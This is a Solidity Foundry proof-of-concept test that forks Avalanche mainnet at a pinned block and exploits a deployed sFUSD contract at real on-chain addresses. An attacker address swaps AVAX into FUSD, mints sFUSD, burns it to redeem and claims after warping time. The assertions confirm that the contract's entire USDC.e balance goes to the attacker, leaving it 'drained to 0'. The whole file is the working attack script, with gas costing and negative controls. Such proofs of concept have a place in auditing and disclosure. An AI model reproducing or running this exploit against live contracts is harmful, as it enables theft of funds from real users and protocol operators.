// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20G {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}
interface IRouterG {
    function swapExactAVAXForTokens(uint amountOutMin, address[] calldata path, address to, uint deadline) external payable returns (uint[] memory amounts);
    function getAmountsOut(uint amountIn, address[] calldata path) external view returns (uint[] memory amounts);
    function getAmountsIn(uint amountOut, address[] calldata path) external view returns (uint[] memory amounts);
}
interface IsFUSDG {
    function mint(address, uint256) external;
    function burnToRedeem(uint256, address) external;
    function claim(address) external;
    function claimDelay() external view returns (uint256);
    function redemptionFee() external view returns (uint256);
    function owner() external view returns (address);
    function withdraw(address, uint256) external;
}

contract FreshPinPoC is Test {
    uint256 constant PIN = 104491104;
    address constant ATTACKER = address(0xA11CE);
    address constant ROUTER = 0x60aE616a2155Ee3d9A68541Ba4544862310933d4;
    address constant WAVAX = 0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7;
    address constant MIM = 0x130966628846BFd36ff31a822705796e8cb8C18D;
    address constant FUSD = 0xc6636e205460bE6073b65094422910161d767ef2;
    address constant sFUSD = 0x85a0A3A7A475A76c7116B30e85Af01E58a20f41D;
    address constant USDCe = 0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664;

    function setUp() public { require(block.number == PIN, "wrong pin"); }

    function _path() internal pure returns (address[] memory p) { p = new address[](3); p[0]=WAVAX; p[1]=MIM; p[2]=FUSD; }

    function test_fresh_max_exploit_and_controls() public {
        assertEq(block.chainid, 43114, "chainid");
        emit log_named_uint("pin_block", block.number);
        emit log_named_uint("basefee", block.basefee);
        emit log_named_uint("sfusd_usdce_before", IERC20G(USDCe).balanceOf(sFUSD));
        emit log_named_uint("claimDelay", IsFUSDG(sFUSD).claimDelay());
        emit log_named_uint("redemptionFee", IsFUSDG(sFUSD).redemptionFee());
        assertEq(IERC20G(USDCe).balanceOf(sFUSD), 101194, "sfusd usdce");
        assertEq(IsFUSDG(sFUSD).claimDelay(), 2592000, "claimDelay");
        assertEq(IsFUSDG(sFUSD).redemptionFee(), 10, "fee");
        assertEq(IsFUSDG(sFUSD).owner(), 0x57E04786E231Af3343562C062E0d058F25daCE9E, "owner");

        uint256 minBurn = 101295295295295296; // floor payout 101194
        uint256 avaxIn = 1_040_093_555_581; // live getAmountsIn for minBurn
        uint256[] memory q = IRouterG(ROUTER).getAmountsOut(avaxIn, _path());
        emit log_named_uint("quote_fusd_out_for_min_avax", q[2]);
        require(q[2] >= minBurn, "quote insufficient");
        vm.deal(ATTACKER, 0.001 ether);
        uint256 g0 = gasleft();

        uint256 g = gasleft();
        vm.prank(ATTACKER);
        IRouterG(ROUTER).swapExactAVAXForTokens{value: avaxIn}(0, _path(), ATTACKER, block.timestamp + 1000);
        uint256 gSwap = g - gasleft() + 21000;

        g = gasleft();
        vm.prank(ATTACKER);
        IERC20G(FUSD).approve(sFUSD, type(uint256).max);
        uint256 gAppr = g - gasleft() + 21000;

        g = gasleft();
        vm.prank(ATTACKER);
        IsFUSDG(sFUSD).mint(ATTACKER, minBurn);
        uint256 gMint = g - gasleft() + 21000;

        g = gasleft();
        vm.prank(ATTACKER);
        IsFUSDG(sFUSD).burnToRedeem(minBurn, USDCe);
        uint256 gBurn = g - gasleft() + 21000;

        // Negative control: claim before delay reverts
        vm.prank(ATTACKER); vm.expectRevert();
        IsFUSDG(sFUSD).claim(USDCe);
        // Negative control: owner-only withdraw reverts
        vm.prank(ATTACKER); vm.expectRevert();
        IsFUSDG(sFUSD).withdraw(USDCe, 1);

        vm.warp(block.timestamp + IsFUSDG(sFUSD).claimDelay() + 2);
        g = gasleft();
        vm.prank(ATTACKER);
        IsFUSDG(sFUSD).claim(USDCe);
        uint256 gClaim = g - gasleft() + 21000;

        uint256 usdc = IERC20G(USDCe).balanceOf(ATTACKER);
        uint256 gasTotal = gSwap + gAppr + gMint + gBurn + gClaim;
        emit log_named_uint("gas_swap", gSwap);
        emit log_named_uint("gas_approve", gAppr);
        emit log_named_uint("gas_mint", gMint);
        emit log_named_uint("gas_burn", gBurn);
        emit log_named_uint("gas_claim", gClaim);
        emit log_named_uint("gas_total", gasTotal);
        emit log_named_uint("usdc_received_raw", usdc);
        emit log_named_uint("sfusd_usdce_after", IERC20G(USDCe).balanceOf(sFUSD));
        emit log_named_uint("fusd_leftover_raw", IERC20G(FUSD).balanceOf(ATTACKER));
        emit log_named_uint("avax_swap_wei", avaxIn);
        emit log_named_uint("timestamp_after_claim", block.timestamp);
        assertEq(usdc, 101194, "max claim 101194");
        assertEq(IERC20G(USDCe).balanceOf(sFUSD), 0, "sfusd drained to 0");
        assertEq(g0 > gasleft(), true);
    }
}
